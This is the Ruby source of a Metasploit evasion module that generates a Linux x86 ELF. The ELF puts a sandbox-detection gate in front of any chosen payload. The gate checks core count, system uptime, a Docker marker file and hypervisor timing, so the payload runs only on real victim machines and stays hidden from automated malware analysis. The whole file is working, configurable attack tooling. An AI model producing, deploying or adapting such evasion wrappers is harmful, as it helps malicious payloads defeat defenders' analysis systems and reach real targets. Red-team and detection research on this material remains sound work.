##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Evasion

  include Msf::Payload::Linux::X86::SandboxEvasion

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'Linux x86 Sandbox Environment Gate',
        'Description' => %q{
          Generates a Linux x86 ELF whose entry point is a pre-execution
          environment gate designed to detect and evade automated malware
          analysis sandboxes, hypervisors and containerized environments.
        },
        'Author' => ['Massimo Bertocchi'],
        'License' => MSF_LICENSE,
        'Platform' => 'linux',
        'Arch' => [ARCH_X86],
        'Targets' => [['Linux x86', {}]],
        'DefaultTarget' => 0,
        'DefaultOptions' => { 'PayloadLinuxMinKernel' => '3.17' }
      )
    )

    register_options(
      [
        OptString.new('FILENAME', [true, 'Output filename', 'payload.elf']),
        OptInt.new('CORES', [true, 'Minimum CPU cores required to pass check', 2]),
        OptInt.new('UPTIME', [true, 'Minimum system uptime in seconds required to pass check', 600]),
        OptBool.new('CHECK_DOCKER', [true, 'Enable /.dockerenv container detection check', true]),
        OptBool.new('CHECK_VIRT', [true, 'Enable RDTSC hypervisor latency detection (WARNING: Will kill payload on Cloud VMs)', false])
      ]
    )
  end

  def run
    raw_payload = payload.encoded
    if raw_payload.blank?
      fail_with(Failure::BadConfig, 'Failed to generate payload')
    end
    if Msf::Util::EXE.elf?(raw_payload)
      fail_with(Failure::BadConfig, 'Cannot prepend the sandbox gate to an ELF payload without a compatible shellcode loader; set PayloadLinuxMinKernel to 3.17 or select a shellcode payload')
    end

    gate_stub = sandbox_evasion(datastore['CORES'], datastore['UPTIME'], datastore['CHECK_DOCKER'], datastore['CHECK_VIRT'])
    if gate_stub.blank?
      fail_with(Failure::BadConfig, 'Gate stub assembly failed')
    end

    combined = gate_stub + raw_payload
    final_elf = Msf::Util::EXE.to_linux_x86_elf(framework, combined)

    File.binwrite(datastore['FILENAME'], final_elf)
    File.chmod(0o755, datastore['FILENAME'])
  end
end
